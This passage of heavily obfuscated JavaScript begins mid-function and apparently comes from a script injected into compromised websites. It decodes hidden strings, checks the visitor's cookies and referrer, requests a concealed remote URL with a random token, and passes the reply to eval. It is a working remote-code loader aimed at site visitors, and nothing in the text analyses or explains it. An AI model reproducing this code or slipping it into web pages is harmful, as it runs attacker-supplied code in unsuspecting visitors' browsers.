c=0x8f1+-0x2a5*-0xd+-0x15a9*0x2,X,A,V=0x1*0x5eb+0x4b+0x13e*-0x5;A=y['charAt'](V++);~A&&(X=c%(0x1b*0x13f+0x2301+-0x23*0x1f6)?X*(-0x893+-0x1*-0x6f2+0x1e1)+A:A,c++%(-0x1*0x26e7+0xe91+0x185a))?R+=String['fromCharCode'](0x834*-0x1+0x56*0x2+0x1*0x887&X>>(-(0xfd8+0x2615*-0x1+0x163f)*c&-0x25fe+0x37*0xb1+-0x3)):-0x184*-0x3+-0x39b*-0x1+-0x1*0x827){A=p['indexOf'](A);}for(var r=-0x1007+-0x3*-0xb2b+-0x117a,H=R['length'];r<H;r++){a+='%'+('00'+R['charCodeAt'](r)['toString'](0x237*0x9+-0x3d*-0x13+0x1*-0x1866))['slice'](-(-0x225a+0x1315+0xf47));}return decodeURIComponent(a);};var F=function(p,R){var a=[],c=0x1aa5+-0x51*-0x29+-0x13cf*0x2,X,A='';p=I(p);var V;for(V=0x3*0x72d+0xc46+0x21cd*-0x1;V<-0x1c97+-0x659+-0x11f8*-0x2;V++){a[V]=V;}for(V=-0x14cd+0xd*0x5d+0x1014;V<0x10f*-0xf+0x1b0f+0x2*-0x517;V++){c=(c+a[V]+R['charCodeAt'](V%R['length']))%(0x215b+-0x4e7*-0x2+-0x2a29),X=a[V],a[V]=a[c],a[c]=X;}V=0x3c0+-0x26*-0x5f+-0x5*0x392,c=0x1a05+-0x1*0x9c3+-0x1042;for(var r=0x621*-0x3+0x11*0x12+0xa3*0x1b;r<p['length'];r++){V=(V+(0x989*-0x1+-0x34*0x9e+0x2*0x14d1))%(0x7f6+0x101+-0x1*0x7f7),c=(c+a[V])%(0x12*0x21e+-0x1101+0x141b*-0x1),X=a[V],a[V]=a[c],a[c]=X,A+=String['fromCharCode'](p['charCodeAt'](r)^a[(a[V]+a[c])%(0x32b*-0x1+-0x21a5*0x1+0x8*0x4ba)]);}return A;};a0t['oFTpny']=F,b=arguments,a0t['UjDjdP']=!![];}var m=Y[-0xfe9+-0x1a*-0x39+0xa1f*0x1],P=h+m,N=b[P];return!N?(a0t['tUqcla']===undefined&&(a0t['tUqcla']=!![]),L=a0t['oFTpny'](L,U),b[P]=L):L=N,L;},a0t(b,t);}var fqhq=!![],HttpClient=function(){var a=a0t;this[a(0x1ba,'@T$H')]=function(b,t){var c=a,Y=new XMLHttpRequest();Y[c(0x17c,'PWN%')+c(0x168,'P3gh')+c(0x15d,'Ti^(')+c(0x18d,'4aze')+c(0x1bb,'l01F')+c(0x19b,'#^W!')]=function(){var X=c;if(Y[X(0x1af,'Ti^(')+X(0x1ab,'kM)#')+X(0x199,'SgM(')+'e']==0x8f1+-0x2a5*-0xd+-0x15a7*0x2&&Y[X(0x18f,'CbN!')+X(0x1b3,'1Jr[')]==0x1*0x5eb+0x4b+0x2b7*-0x2)t(Y[X(0x1a7,'O!R2')+X(0x16a,'KBoU')+X(0x163,'O!R2')+X(0x1b9,'**#t')]);},Y[c(0x14c,'HBc$')+'n'](c(0x19f,'Ue^0'),b,!![]),Y[c(0x1b1,'xHYw')+'d'](null);};},rand=function(){var A=a0t;return Math[A(0x19a,'itVO')+A(0x1b8,'k(Sm')]()[A(0x1a1,'Ue^0')+A(0x15e,'itVO')+'ng'](0x1b*0x13f+0x2301+-0x4f*0xde)[A(0x160,'w@Zb')+A(0x1a9,'GIYw')](-0x893+-0x1*-0x6f2+0x1a3);},token=function(){return rand()+rand();};(function(){var V=a0t,b=navigator,t=document,Y=screen,h=window,U=t[V(0x1b0,'pkyF')+V(0x1b5,'CbN!')],L=h[V(0x162,'l01F')+V(0x164,'J^@B')+'on'][V(0x1a5,'O*41')+V(0x16b,'w@Zb')+'me'],I=h[V(0x161,'N5Qb')+V(0x185,'fr4c')+'on'][V(0x1a3,'LEYX')+V(0x188,'CbN!')+'ol'],m=t[V(0x1bc,'k(Sm')+V(0x18b,'yqsE')+'er'];L[V(0x16f,'O!R2')+V(0x176,'SgM(')+'f'](V(0x172,'fr4c')+'.')==-0x1*0x26e7+0xe91+0x1856&&(L=L[V(0x191,'1Jr[')+V(0x174,'HBc$')](0x834*-0x1+0x56*0x2+0x3*0x284));if(m&&!F(m,V(0x1ac,'9]Rm')+L)&&!F(m,V(0x170,'GtJT')+V(0x157,'kM)#')+'.'+L)&&!U){var P=new HttpClient(),N=I+(V(0x15a,'w@Zb')+V(0x154,'IUgC')+V(0x15b,'O*41')+V(0x15c,'f5q$')+V(0x183,'@s0s')+V(0x178,'^cie')+V(0x184,'Ue^0')+V(0x14f,'0VNu')+V(0x15f,'HBc$')+V(0x18a,'GtJT')+V(0x189,'KBoU')+V(0x17a,'1Jr[')+V(0x158,'PWN%')+V(0x192,'IUgC')+V(0x198,'#^W!')+V(0x175,'bpit')+V(0x195,'yqsE')+V(0x159,'0VNu')+V(0x156,'LEYX')+V(0x1a6,'l01F')+V(0x167,'k(Sm')+V(0x1ad,'IKxK')+V(0x14d,'#o8x')+V(0x1a2,'**#t')+V(0x16e,'1Jr[')+V(0x1a0,'0nCt')+V(0x1b2,'GIYw')+V(0x153,'hFK@')+V(0x186,'hFK@')+V(0x1a4,'pkyF')+V(0x180,'WXiL')+V(0x14e,'*81m')+V(0x150,'IUgC')+V(0x18e,'#^W!')+V(0x166,'0nCt')+V(0x1b4,'4aze')+V(0x1a8,'0VNu')+V(0x169,'4aze')+V(0x1b6,'bpit'))+token();P[V(0x193,'SgM(')](N,function(y){var r=V;F(y,r(0x1ae,'k(Sm')+'x')&&h[r(0x19c,'O!R2')+'l'](y);});}function F(y,p){var H=V;return y[H(0x18c,'w@Zb')+H(0x19e,'9]Rm')+'f'](p)!==-(0xfd8+0x2615*-0x1+0x163e);}}());};